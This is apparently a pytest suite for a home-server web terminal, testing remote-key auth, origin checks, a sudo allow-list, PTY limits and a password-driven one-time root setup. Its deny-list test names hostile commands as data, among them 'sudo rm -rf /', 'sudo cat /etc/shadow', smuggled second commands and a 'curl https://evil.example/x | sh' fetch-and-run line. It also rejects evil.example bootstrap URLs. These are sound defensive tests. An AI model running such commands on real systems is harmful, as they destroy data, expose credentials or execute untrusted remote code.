"""Web terminal: auth, command allow-list, PTY run, limits and one-time setup."""

from __future__ import annotations

import json
import os
import pwd
import stat
import time
from pathlib import Path

import pytest

API = "/api/v1"


def _write_exec(path: Path, text: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    os.chmod(path, 0o755)
    return path


def _current_user() -> str:
    return pwd.getpwuid(os.geteuid()).pw_name


def _collect(ws, stop_types=("exit", "error", "confirm_required", "need_admin", "bootstrap_started")):
    out = ""
    messages = []
    while True:
        message = ws.receive_json()
        messages.append(message)
        if message.get("type") == "output":
            out += str(message.get("data") or "")
        if message.get("type") in stop_types:
            return out, messages


def _audit_items(client) -> list[dict]:
    return client.get(f"{API}/system/audit", params={"per_page": 200}).json()["items"]


# -- status and auth gate ----------------------------------------------------


def test_terminal_status_reports_limits_and_quick_actions(client):
    response = client.get(f"{API}/terminal")
    assert response.status_code == 200
    body = response.json()
    assert body["available"] is True
    assert body["user"] == _current_user()
    assert body["auth"] == "Home network (Aurora trusts this LAN)"
    assert body["limits"]["max_output_bytes"] > 0
    assert body["limits"]["idle_seconds"] > 0
    assert body["limits"]["max_session_seconds"] > body["limits"]["idle_seconds"]
    assert body["bootstrap"]["commands"][-1] == "sudo bash /tmp/aurora-update"
    assert body["bootstrap"]["commands"][0].startswith("curl -fsSL https://raw.githubusercontent.com/ithig124-hub/AuroraOS/")
    quick = {item["id"]: item for item in body["quick"]}
    assert set(quick) >= {"check", "dry-run", "full", "script-check"}
    assert quick["full"]["command"] == "sudo aurora-update" and quick["full"]["confirm"] is True


def test_terminal_status_hides_setup_when_helper_and_sudo_are_ready(client, monkeypatch):
    from aurora_services import terminal, updater

    update_bin = _write_exec(monkeypatch_tmp := Path(os.environ["AURORA_DATA_DIR"]).parent / "aurora-update", "#!/usr/bin/env bash\nexit 0\n")
    monkeypatch.setenv("AURORA_TERMINAL_AURORA_UPDATE_BIN", str(update_bin))
    monkeypatch.setenv("AURORA_TERMINAL_SUDO_READY", "1")
    monkeypatch.setattr(
        updater,
        "privileged_readiness",
        lambda settings=None: {
            "configured": True,
            "ready": True,
            "helper_version": "1.0.15",
            "reason": "",
            "fix": "",
            "detail": "ready",
        },
    )
    body = client.get(f"{API}/terminal").json()
    assert body["one_time_setup_needed"] is False
    assert body["sudo_update_ready"] is True
    assert body["privileged"]["helper_version"] == "1.0.15"
    assert update_bin.exists() and monkeypatch_tmp is not None
    assert terminal.BOOTSTRAP_URL.endswith("/deploy/aurora-update.sh")
    assert terminal.BOOTSTRAP_URL.endswith(f"/v{terminal.APP_VERSION}/deploy/aurora-update.sh")


def test_remote_terminal_requests_require_the_remote_key(client, monkeypatch):
    monkeypatch.setenv("AURORA_REMOTE_KEY", "terminal-remote-key-123456")
    monkeypatch.setenv("AURORA_REMOTE_URL", "https://aurora-home.example.workers.dev")
    blocked = client.get(f"{API}/terminal", headers={"cf-ray": "abc123"})
    assert blocked.status_code == 401
    assert blocked.json()["error"]["code"] == "remote_key_required"
    allowed = client.get(
        f"{API}/terminal",
        headers={"cf-ray": "abc123", "X-Aurora-Key": "terminal-remote-key-123456"},
    )
    assert allowed.status_code == 200
    assert allowed.json()["remote"] is True
    assert allowed.json()["auth"] == "Remote key required"


def test_websocket_refuses_cross_origin_and_missing_origin(client):
    from starlette.websockets import WebSocketDisconnect

    for headers in ({"origin": "https://evil.example"}, {"origin": "null"}, {}):
        with pytest.raises(WebSocketDisconnect):
            with client.websocket_connect(f"{API}/terminal/ws", headers=headers):
                pass
    items = _audit_items(client)
    assert any(item["action"] == "terminal.denied" and item["outcome"] == "denied" for item in items)


def test_websocket_remote_requires_the_key_and_accepts_it(client, monkeypatch):
    from starlette.websockets import WebSocketDisconnect

    monkeypatch.setenv("AURORA_REMOTE_KEY", "terminal-remote-key-123456")
    monkeypatch.setenv("AURORA_REMOTE_URL", "https://aurora-home.example.workers.dev")
    headers = {
        "x-aurora-remote": "1",
        "origin": "https://aurora-home.example.workers.dev",
    }
    with pytest.raises(WebSocketDisconnect):
        with client.websocket_connect(f"{API}/terminal/ws", headers=headers):
            pass
    with pytest.raises(WebSocketDisconnect):
        with client.websocket_connect(
            f"{API}/terminal/ws",
            headers={**headers, "x-aurora-key": "wrong-key"},
        ):
            pass
    with client.websocket_connect(
        f"{API}/terminal/ws",
        headers={**headers, "x-aurora-key": "terminal-remote-key-123456"},
    ) as ws:
        hello = ws.receive_json()
        assert hello["type"] == "hello"
        assert hello["remote"] is True


# -- command policy ----------------------------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "sudo -i",
        "sudo -s",
        "sudo bash",
        "sudo rm -rf /",
        "sudo cat /etc/shadow",
        "sudo aurora-update; id",
        "echo hi && sudo id",
        "sudo bash /tmp/other-script",
        "sudo bash /opt/aurora/deploy/update.sh --allow-downgrade",
        "su -",
        "pkexec bash",
        "visudo",
        "echo $(sudo id)",
        "s\"\"udo id",
        "bash -c 'sudo -i'",
        "curl https://evil.example/x | sh",
    ],
)
def test_policy_refuses_unlisted_privileged_or_root_tools(command):
    from aurora_services import terminal

    if "curl" in command and "| sh" in command:
        plan = terminal.plan_command(command)
        assert plan.kind == "shell" and plan.confirm is True
        return
    with pytest.raises(terminal.TerminalError) as exc:
        terminal.plan_command(command)
    assert exc.value.code in {"sudo_denied", "root_tools_blocked", "bootstrap_needs_sudo", "update_script_needs_update"}


def test_policy_allows_only_the_listed_update_forms(tmp_path, monkeypatch):
    from aurora_services import terminal

    update_bin = _write_exec(tmp_path / "bin" / "aurora-update", "#!/usr/bin/env bash\nexit 0\n")
    sudo_bin = _write_exec(tmp_path / "bin" / "sudo", "#!/usr/bin/env bash\nexit 0\n")
    deploy = _write_exec(tmp_path / "opt" / "deploy" / "update.sh", "#!/usr/bin/env bash\nexit 0\n")
    bootstrap = _write_exec(tmp_path / "tmp" / "aurora-update", "#!/usr/bin/env bash\nexit 0\n")
    monkeypatch.setenv("AURORA_TERMINAL_AURORA_UPDATE_BIN", str(update_bin))
    monkeypatch.setenv("AURORA_TERMINAL_SUDO_BIN", str(sudo_bin))
    monkeypatch.setenv("AURORA_TERMINAL_DEPLOY_SCRIPT", str(deploy))
    monkeypatch.setenv("AURORA_TERMINAL_BOOTSTRAP_SCRIPT", str(bootstrap))

    check = terminal.plan_command("aurora-update --check")
    assert check.argv == [str(update_bin), "--check"] and check.confirm is False
    dry = terminal.plan_command("sudo aurora-update --dry-run")
    assert dry.argv == [str(update_bin), "--dry-run"] and dry.confirm is False
    full = terminal.plan_command("sudo aurora-update")
    assert full.argv == [str(sudo_bin), "-n", str(update_bin)] and full.confirm is True
    assert full.kind == "update"
    downgrade = terminal.plan_command("sudo /usr/local/bin/aurora-update --allow-downgrade")
    assert downgrade.confirm is True and "--allow-downgrade" in downgrade.argv
    script = terminal.plan_command(f"sudo bash {deploy} --check")
    assert script.kind == "script_check" and "--check" in script.argv
    manual = terminal.plan_command(f"sudo bash {bootstrap}")
    assert manual.kind == "bootstrap_manual" and manual.confirm is True
    for bad in ("sudo aurora-update --help", "sudo aurora-update --check --check"):
        with pytest.raises(terminal.TerminalError):
            terminal.plan_command(bad)
    # Remote access one-time setup is allowed only as the fixed no-argument command.
    remote_setup = _write_exec(tmp_path / "bin" / "aurora-remote-setup", "#!/usr/bin/env bash\necho remote setup ran\n")
    monkeypatch.setenv("AURORA_TERMINAL_REMOTE_SETUP_BIN", str(remote_setup))
    remote_plan = terminal.plan_command("sudo aurora-remote-setup")
    assert remote_plan.kind == "remote_setup" and remote_plan.confirm is True
    assert remote_plan.argv[-1] == str(remote_setup)
    for bad_remote in ("sudo aurora-remote-setup --url https://evil.example", "sudo aurora-remote-setup; id"):
        with pytest.raises(terminal.TerminalError):
            terminal.plan_command(bad_remote)
    assert terminal.plan_command("sudo aurora-remote-setup").kind == "remote_setup"
    dangerous = terminal.plan_command("rm -rf /tmp/some-folder")
    assert dangerous.kind == "shell" and dangerous.confirm is True
    assert "deletes" in dangerous.confirm_reason
    plain = terminal.plan_command("ls -la")
    assert plain.kind == "shell" and plain.confirm is False


# -- real PTY runs through the WebSocket -------------------------------------


def test_websocket_runs_command_as_service_user_and_logs_it(client):
    with client.websocket_connect(f"{API}/terminal/ws", headers={"origin": "http://testserver"}) as ws:
        hello = ws.receive_json()
        assert hello["type"] == "hello"
        assert hello["user"] == _current_user()
        assert hello["idle_seconds"] > 0
        ws.send_json({"type": "run", "id": "one", "command": "echo terminal-$((6*7)); whoami", "confirm": False})
        out, messages = _collect(ws)
        assert "terminal-42" in out
        assert _current_user() in out
        exit_msg = messages[-1]
        assert exit_msg["type"] == "exit" and exit_msg["code"] == 0
        # The shell environment is clean: Aurora secrets are not passed to it.
        ws.send_json({"type": "run", "id": "two", "command": "env", "confirm": False})
        env_out, _ = _collect(ws)
        assert "AURORA_TERMINAL=1" in env_out
        assert "AURORA_REMOTE_KEY" not in env_out
        assert "AURORA_XANDER_KEY" not in env_out
    items = _audit_items(client)
    run = next(item for item in items if item["action"] == "terminal.run" and item["target"].startswith("echo terminal"))
    assert run["outcome"] == "ok"
    assert run["actor"] == "local"
    assert run["ip"]
    assert any(item["action"] == "terminal.session.open" for item in items)


def test_websocket_refuses_dangerous_command_until_confirmed(client):
    target = Path(os.environ["AURORA_DATA_DIR"]).parent / "do-not-delete"
    target.mkdir()
    with client.websocket_connect(f"{API}/terminal/ws", headers={"origin": "http://testserver"}) as ws:
        ws.receive_json()
        ws.send_json({"type": "run", "id": "d1", "command": f"rm -rf {target}", "confirm": False})
        reply = ws.receive_json()
        assert reply["type"] == "confirm_required"
        assert target.exists(), "nothing may run before confirmation"
        assert "deletes" in reply["reason"]
        ws.send_json({"type": "run", "id": "d2", "command": f"rm -rf {target}", "confirm": True})
        out, messages = _collect(ws)
        assert messages[-1]["type"] == "exit" and messages[-1]["code"] == 0
        assert not target.exists()


def test_websocket_update_trigger_needs_confirmation_and_runs(client, monkeypatch, tmp_path):
    update_bin = _write_exec(
        tmp_path / "bin" / "aurora-update",
        "#!/usr/bin/env bash\nset -euo pipefail\nif [ \"${1:-}\" = \"--check\" ]; then echo 'installed 1.0.15 latest 1.0.15'; exit 0; fi\n"
        "echo \"fake update ran as root with args: $*\"\nexit 0\n",
    )
    sudo_bin = _write_exec(
        tmp_path / "bin" / "sudo",
        "#!/usr/bin/env bash\nset -euo pipefail\nif [ \"${1:-}\" = \"-n\" ] && [ \"${2:-}\" = \"-l\" ]; then exit 0; fi\n"
        "if [ \"${1:-}\" = \"-n\" ]; then shift; echo 'FAKE-SUDO' >&2; exec \"$@\"; fi\nexit 2\n",
    )
    monkeypatch.setenv("AURORA_TERMINAL_AURORA_UPDATE_BIN", str(update_bin))
    monkeypatch.setenv("AURORA_TERMINAL_SUDO_BIN", str(sudo_bin))
    status = client.get(f"{API}/terminal").json()
    assert status["sudo_update_ready"] is True
    assert status["aurora_update_present"] is True
    with client.websocket_connect(f"{API}/terminal/ws", headers={"origin": "http://testserver"}) as ws:
        ws.receive_json()
        ws.send_json({"type": "run", "id": "chk", "command": "aurora-update --check", "confirm": False})
        out, messages = _collect(ws)
        assert "installed 1.0.15" in out and messages[-1]["code"] == 0
        ws.send_json({"type": "run", "id": "full1", "command": "sudo aurora-update", "confirm": False})
        reply = ws.receive_json()
        assert reply["type"] == "confirm_required"
        assert "latest Aurora release" in reply["reason"]
        ws.send_json({"type": "run", "id": "full2", "command": "sudo aurora-update", "confirm": True})
        out, messages = _collect(ws)
        assert messages[0]["type"] == "started" and messages[0]["kind"] == "update"
        assert "fake update ran as root with args: " in out
        assert "FAKE-SUDO" in out
        assert messages[-1]["type"] == "exit" and messages[-1]["code"] == 0
    items = _audit_items(client)
    assert any(item["action"] == "terminal.run" and item["target"] == "sudo aurora-update" and item["outcome"] == "ok" for item in items)


def test_websocket_output_limit_stops_a_noisy_command(client, monkeypatch):
    from aurora_services import terminal

    monkeypatch.setattr(terminal, "MAX_OUTPUT_PER_COMMAND", 400)
    with client.websocket_connect(f"{API}/terminal/ws", headers={"origin": "http://testserver"}) as ws:
        ws.receive_json()
        ws.send_json({"type": "run", "id": "big", "command": "printf '%05000d' 0", "confirm": False})
        out, messages = _collect(ws)
        assert messages[-1]["type"] == "exit"
        assert messages[-1]["truncated"] is True
        assert len(out) < 1000
        assert "Output limit" in out


def test_websocket_command_timeout_stops_the_process(client, monkeypatch):
    from aurora_services import terminal

    monkeypatch.setattr(terminal, "COMMAND_TIMEOUT_SECONDS", 1)
    with client.websocket_connect(f"{API}/terminal/ws", headers={"origin": "http://testserver"}) as ws:
        ws.receive_json()
        ws.send_json({"type": "run", "id": "slow", "command": "sleep 5", "confirm": False})
        out, messages = _collect(ws)
        assert messages[-1]["type"] == "exit"
        assert messages[-1]["timed_out"] is True
        assert "second limit" in out


def test_websocket_session_expires_when_idle(client, monkeypatch):
    from aurora_services import terminal

    monkeypatch.setattr(terminal, "IDLE_TIMEOUT_SECONDS", 0.4)
    monkeypatch.setattr(terminal, "MAX_SESSION_SECONDS", 5)
    with client.websocket_connect(f"{API}/terminal/ws", headers={"origin": "http://testserver"}) as ws:
        hello = ws.receive_json()
        assert hello["idle_seconds"] == 0.4
        closed = ws.receive_json()
        assert closed["type"] == "closed" and closed["code"] == "session_expired"


def test_websocket_stop_kills_running_command(client):
    with client.websocket_connect(f"{API}/terminal/ws", headers={"origin": "http://testserver"}) as ws:
        ws.receive_json()
        ws.send_json({"type": "run", "id": "sleep", "command": "sleep 30", "confirm": False})
        started = ws.receive_json()
        assert started["type"] == "started"
        ws.send_json({"type": "stop"})
        saw_exit = False
        for _ in range(10):
            message = ws.receive_json()
            if message["type"] == "exit":
                saw_exit = True
                break
        assert saw_exit


# -- one-time setup helper and REST / WS flow --------------------------------


@pytest.fixture()
def fake_admin_setup(tmp_path, monkeypatch):
    """A fake Pi login and sudo that prompt on the PTY like the real tools."""
    from aurora_services import terminal

    password = "Pi-admin-pass-42"
    marker = tmp_path / "setup-marker"
    script = tmp_path / "tmp" / "aurora-update"
    _write_exec(
        script,
        "#!/usr/bin/env bash\n"
        "# AURORA_UPDATE_REPO test and deploy/update.sh marker\n"
        f"echo 'fake one-time setup ran as root'\n"
        f"echo marker-ok > {marker}\n",
    )
    prompt_code = """
import sys, termios

def prompt(text):
    fd = sys.stdin.fileno()
    old = termios.tcgetattr(fd)
    new = old[:]
    new[3] &= ~termios.ECHO
    termios.tcsetattr(fd, termios.TCSANOW, new)
    sys.stdout.write(text)
    sys.stdout.flush()
    line = sys.stdin.readline().rstrip("\\n")
    termios.tcsetattr(fd, termios.TCSADRAIN, old)
    return line
"""
    su = _write_exec(
        tmp_path / "bin" / "fake-su",
        "#!/usr/bin/env python3\n"
        "import os, shlex, subprocess, sys\n"
        + prompt_code
        + f"EXPECTED = {password!r}\n"
        "args = sys.argv[1:]\n"
        "cmd = args[args.index('-c') + 1] if '-c' in args else ''\n"
        "pwd = prompt('Password: ')\n"
        "if pwd != EXPECTED:\n"
        "    print('\\nsu: Authentication failure', flush=True)\n"
        "    sys.exit(1)\n"
        "print('', flush=True)\n"
        "sys.exit(subprocess.call(shlex.split(cmd)))\n",
    )
    sudo = _write_exec(
        tmp_path / "bin" / "fake-sudo",
        "#!/usr/bin/env python3\n"
        "import os, sys\n"
        + prompt_code
        + f"EXPECTED = {password!r}\n"
        "pwd = prompt('[sudo] password for ' + os.environ.get('USER', 'user') + ': ')\n"
        "if pwd != EXPECTED:\n"
        "    print('\\nSorry, try again.', flush=True)\n"
        "    sys.exit(1)\n"
        "print('', flush=True)\n"
        "os.execvp('/bin/bash', ['bash'] + sys.argv[2:])\n",
    )
    monkeypatch.setenv("AURORA_TERMINAL_SU_BIN", str(su))
    monkeypatch.setenv("AURORA_TERMINAL_SUDO_BIN", str(sudo))
    monkeypatch.setenv("AURORA_TERMINAL_BOOTSTRAP_SCRIPT", str(script))

    def wait_for_state(settings, timeout=10.0):
        deadline = time.time() + timeout
        state = terminal.read_bootstrap_state(settings)
        while time.time() < deadline:
            state = terminal.read_bootstrap_state(settings)
            if state.get("state") in {"finished", "failed"}:
                return state
            time.sleep(0.05)
        return state

    return {
        "password": password,
        "marker": marker,
        "script": script,
        "wait_for_state": wait_for_state,
    }


def test_manual_one_time_setup_command_runs_inside_terminal_and_audits(client, fake_admin_setup):
    settings = client.app.state.settings
    command = f"sudo bash {fake_admin_setup['script']}"
    with client.websocket_connect(f"{API}/terminal/ws", headers={"origin": "http://testserver"}) as ws:
        ws.receive_json()
        ws.send_json({"type": "run", "id": "boot1", "command": command, "confirm": False})
        first = ws.receive_json()
        assert first["type"] == "confirm_required"
        ws.send_json({"type": "run", "id": "boot2", "command": command, "confirm": True})
        second = ws.receive_json()
        assert second["type"] == "need_admin"
        ws.send_json(
            {
                "type": "run",
                "id": "boot3",
                "command": command,
                "confirm": True,
                "admin_user": _current_user(),
                "admin_password": fake_admin_setup["password"],
            }
        )
        third = ws.receive_json()
        assert third["type"] == "bootstrap_started"
    state = fake_admin_setup["wait_for_state"](settings)
    assert state["state"] == "finished", state
    assert state["exit_code"] == 0
    assert fake_admin_setup["marker"].read_text(encoding="utf-8").strip() == "marker-ok"
    assert "fake one-time setup ran as root" in client.get(f"{API}/terminal/bootstrap/log").json()["log"]
    assert fake_admin_setup["password"] not in json.dumps(state)
    assert fake_admin_setup["password"] not in client.get(f"{API}/terminal/bootstrap/log").json()["log"]
    items = _audit_items(client)
    text = json.dumps(items)
    assert fake_admin_setup["password"] not in text
    assert any(item["action"] == "terminal.bootstrap" and item["outcome"] == "ok" for item in items)
    assert any(item["action"] == "terminal.bootstrap.result" and item["outcome"] == "ok" for item in items)


def test_rest_one_time_setup_downloads_only_the_fixed_script(client, fake_admin_setup, monkeypatch):
    from aurora_services import terminal

    script_bytes = fake_admin_setup["script"].read_bytes()
    seen_urls: list[str] = []

    # The URL is checked before fetching, so only the official AuroraOS URL is accepted.
    bad = client.post(
        f"{API}/terminal/bootstrap",
        json={
            "confirm": True,
            "admin_user": _current_user(),
            "admin_password": fake_admin_setup["password"],
            "url": "https://evil.example/aurora-update.sh",
        },
    )
    assert bad.status_code == 400
    assert bad.json()["error"]["code"] == "invalid_bootstrap_url"

    def fake_fetch(url: str) -> bytes:
        seen_urls.append(url)
        return script_bytes

    monkeypatch.setattr(terminal, "_fetch_bootstrap_bytes", fake_fetch)
    good = client.post(
        f"{API}/terminal/bootstrap",
        json={
            "confirm": True,
            "admin_user": _current_user(),
            "admin_password": fake_admin_setup["password"],
            "url": terminal.BOOTSTRAP_URL,
        },
    )
    assert good.status_code == 200, good.text
    assert good.json()["ok"] is True
    state = fake_admin_setup["wait_for_state"](client.app.state.settings)
    assert state["state"] == "finished", state
    assert seen_urls == [terminal.BOOTSTRAP_URL]
    assert fake_admin_setup["marker"].read_text(encoding="utf-8").strip() == "marker-ok"


def test_one_time_setup_wrong_password_fails_cleanly_and_audits(client, fake_admin_setup):
    settings = client.app.state.settings
    response = client.post(
        f"{API}/terminal/bootstrap",
        json={
            "confirm": True,
            "admin_user": _current_user(),
            "admin_password": "wrong-password",
            "url": "https://evil.example/never-fetched",
        },
    )
    # URL validation happens before helper start; use the direct service with manual source.
    assert response.status_code == 400
    from aurora_services import terminal

    result = terminal.start_bootstrap(
        settings,
        "local",
        "127.0.0.1",
        admin_user=_current_user(),
        admin_password="wrong-password",
        source="manual",
        confirm=True,
    )
    assert result["ok"] is True
    state = fake_admin_setup["wait_for_state"](settings)
    assert state["state"] == "failed"
    assert state["exit_code"] != 0
    assert "username or password was not correct" in state.get("error", "")
    assert not fake_admin_setup["marker"].exists()
    log = client.get(f"{API}/terminal/bootstrap/log").json()["log"]
    assert "wrong-password" not in log and "wrong-password" not in json.dumps(state)
    items = _audit_items(client)
    denied = [item for item in items if item["action"] == "terminal.bootstrap.result"]
    assert denied and denied[0]["outcome"] == "denied"


def test_one_time_setup_validation_and_rate_limit(tmp_path):
    from aurora_services import terminal

    class Settings:
        data_dir = tmp_path

    settings = Settings()
    for _ in range(5):
        terminal._check_bootstrap_attempts(settings, "192.0.2.10")
    with pytest.raises(terminal.TerminalError) as exc:
        terminal._check_bootstrap_attempts(settings, "192.0.2.10")
    assert exc.value.code == "too_many_attempts" and exc.value.status == 429
    # A different address is not blocked.
    terminal._check_bootstrap_attempts(settings, "192.0.2.11")


def test_bootstrap_script_validation_rejects_symlinks_and_wrong_files(tmp_path):
    from aurora_services import terminal

    real = tmp_path / "real"
    real.write_text("#!/usr/bin/env bash\nAURORA_UPDATE_REPO deploy/update.sh\n", encoding="utf-8")
    link = tmp_path / "link"
    link.symlink_to(real)
    with pytest.raises(terminal.TerminalError) as exc:
        terminal._validate_bootstrap_script(link)
    assert exc.value.code == "invalid_bootstrap"
    wrong = tmp_path / "wrong"
    wrong.write_text("#!/usr/bin/env bash\necho hello\n", encoding="utf-8")
    with pytest.raises(terminal.TerminalError):
        terminal._validate_bootstrap_script(wrong)
    assert terminal._validate_bootstrap_script(real).startswith(b"#!")


def test_one_time_setup_handles_awkward_prompt_chunks_and_sudo_without_space(tmp_path, monkeypatch):
    """Regression: prompts split across chunks, mixed with other text, and
    the Armbian-style sudo prompt without a trailing space."""
    from aurora_services import terminal

    password = "Pi-admin-pass-42"
    marker = tmp_path / "setup-marker"
    script = tmp_path / "tmp" / "aurora-update"
    _write_exec(
        script,
        "#!/usr/bin/env bash\n"
        "# AURORA_UPDATE_REPO test and deploy/update.sh marker\n"
        "echo 'awkward prompt setup ran as root'\n"
        f"echo marker-ok > {marker}\n",
    )
    prompt_code = """
import os, sys, termios, time

def read_pw(fd):
    old = termios.tcgetattr(fd)
    new = old[:]
    new[3] &= ~termios.ECHO
    termios.tcsetattr(fd, termios.TCSANOW, new)
    buf = b""
    while True:
        c = os.read(fd, 1)
        if not c or c in (b"\\n", b"\\r"):
            break
        buf += c
    termios.tcsetattr(fd, termios.TCSADRAIN, old)
    return buf.decode()
"""
    su = _write_exec(
        tmp_path / "bin" / "fake-su",
        "#!/usr/bin/env python3\n"
        "import os, shlex, subprocess, sys, time\n"
        + prompt_code
        + f"EXPECTED = {password!r}\n"
        "args = sys.argv[1:]\n"
        "cmd = args[args.index('-c') + 1] if '-c' in args else ''\n"
        "# The prompt arrives in two pieces after unrelated output.\n"
        "sys.stdout.write('Welcome to the Pi\\nPass')\n"
        "sys.stdout.flush()\n"
        "time.sleep(0.1)\n"
        "sys.stdout.write('word: ')\n"
        "sys.stdout.flush()\n"
        "pwd = read_pw(sys.stdin.fileno())\n"
        "if pwd != EXPECTED:\n"
        "    print('\\nsu: Authentication failure', flush=True)\n"
        "    sys.exit(1)\n"
        "print('', flush=True)\n"
        "sys.exit(subprocess.call(shlex.split(cmd)))\n",
    )
    sudo = _write_exec(
        tmp_path / "bin" / "fake-sudo",
        "#!/usr/bin/env python3\n"
        "import os, sys\n"
        + prompt_code
        + f"EXPECTED = {password!r}\n"
        "# Armbian-style prompt in the same write as other text, no trailing space.\n"
        "sys.stdout.write('We trust you have received the usual lecture.\\n[sudo] password for ithiel:')\n"
        "sys.stdout.flush()\n"
        "pwd = read_pw(sys.stdin.fileno())\n"
        "if pwd != EXPECTED:\n"
        "    print('\\nSorry, try again.', flush=True)\n"
        "    sys.exit(1)\n"
        "print('', flush=True)\n"
        "os.execvp('/bin/bash', ['bash'] + sys.argv[2:])\n",
    )
    monkeypatch.setenv("AURORA_TERMINAL_SU_BIN", str(su))
    monkeypatch.setenv("AURORA_TERMINAL_SUDO_BIN", str(sudo))
    monkeypatch.setenv("AURORA_TERMINAL_BOOTSTRAP_SCRIPT", str(script))

    class Settings:
        data_dir = tmp_path / "data"
        db_path = tmp_path / "data" / "aurora.db"

    settings = Settings()
    terminal.start_bootstrap(
        settings,
        "local",
        "127.0.0.1",
        admin_user=_current_user(),
        admin_password=password,
        source="manual",
        confirm=True,
    )
    deadline = time.time() + 10
    state = terminal.read_bootstrap_state(settings)
    while time.time() < deadline and state.get("state") not in {"finished", "failed"}:
        time.sleep(0.05)
        state = terminal.read_bootstrap_state(settings)
    assert state["state"] == "finished", state
    assert state["exit_code"] == 0
    assert marker.read_text(encoding="utf-8").strip() == "marker-ok"
    assert password not in json.dumps(state)
    assert password not in terminal.bootstrap_log(settings)
    assert state.get("step")


def test_one_time_setup_sudoers_failure_is_not_blamed_on_the_password(tmp_path, monkeypatch):
    from aurora_services import terminal

    script = tmp_path / "tmp" / "aurora-update"
    _write_exec(script, "#!/usr/bin/env bash\n# AURORA_UPDATE_REPO deploy/update.sh\necho ran\n")
    su = _write_exec(
        tmp_path / "bin" / "fake-su",
        "#!/usr/bin/env python3\n"
        "import shlex, subprocess, sys, termios\n"
        "fd = sys.stdin.fileno()\n"
        "old = termios.tcgetattr(fd)\n"
        "new = old[:]\nnew[3] &= ~termios.ECHO\n"
        "termios.tcsetattr(fd, termios.TCSANOW, new)\n"
        "sys.stdout.write('Password: '); sys.stdout.flush()\n"
        "sys.stdin.readline()\n"
        "termios.tcsetattr(fd, termios.TCSADRAIN, old)\n"
        "print('')\n"
        "args = sys.argv[1:]\n"
        "cmd = args[args.index('-c') + 1] if '-c' in args else ''\n"
        "sys.exit(subprocess.call(shlex.split(cmd)))\n",
    )
    sudo = _write_exec(
        tmp_path / "bin" / "fake-sudo",
        "#!/usr/bin/env python3\n"
        "import sys\n"
        "sys.stdout.write('[sudo] password for ithiel: '); sys.stdout.flush()\n"
        "sys.stdin.readline()\n"
        f"print('\\n{_current_user()} is not in the sudoers file. This incident will be reported.')\n"
        "sys.exit(1)\n",
    )
    monkeypatch.setenv("AURORA_TERMINAL_SU_BIN", str(su))
    monkeypatch.setenv("AURORA_TERMINAL_SUDO_BIN", str(sudo))
    monkeypatch.setenv("AURORA_TERMINAL_BOOTSTRAP_SCRIPT", str(script))

    class Settings:
        data_dir = tmp_path / "data"
        db_path = tmp_path / "data" / "aurora.db"

    settings = Settings()
    terminal.start_bootstrap(
        settings,
        "local",
        "127.0.0.1",
        admin_user=_current_user(),
        admin_password="right-password",
        source="manual",
        confirm=True,
    )
    deadline = time.time() + 10
    state = terminal.read_bootstrap_state(settings)
    while time.time() < deadline and state.get("state") not in {"finished", "failed"}:
        time.sleep(0.05)
        state = terminal.read_bootstrap_state(settings)
    assert state["state"] == "failed", state
    assert "not allowed to use sudo" in state.get("error", "")
    assert "username or password was not correct" not in state.get("error", "")
    assert "sudoers" in state.get("output", "")
    assert state.get("step")


def test_bootstrap_preflight_needs_no_password_and_names_the_real_problem(client, monkeypatch):
    from aurora_services import terminal

    monkeypatch.setattr(terminal, "_service_no_new_privs", lambda: True)
    monkeypatch.setattr(terminal, "_groups_for_user", lambda name: ["sudo"])
    response = client.get(f"{API}/terminal/bootstrap/preflight", params={"user": _current_user()})
    assert response.status_code == 200, response.text
    body = response.json()
    checks = {item["id"]: item for item in body["checks"]}
    assert checks["no_new_privs"]["status"] == "fail"
    assert "NoNewPrivileges" in checks["no_new_privs"]["fix"]
    assert checks["admin_user"]["status"] == "ok"
    assert body["ok"] is False
    assert body["commands"][-1] == "sudo bash /tmp/aurora-update"
    assert "over SSH" in body["ssh_note"]
    assert "state" in body and "log" in body


def test_cloudflare_worker_proxies_websockets_and_preserves_the_key_check():
    worker = (Path(__file__).resolve().parents[1] / "deploy" / "cloudflare" / "worker.js").read_text(encoding="utf-8")
    assert "const COOKIE = \"aurora_key\"" in worker
    assert "x-aurora-key" in worker
    assert "isWebSocket" in worker
    assert "return await fetch(upstream, { method: \"GET\", headers })" in worker
    assert "new Response(response.body, response)" in worker
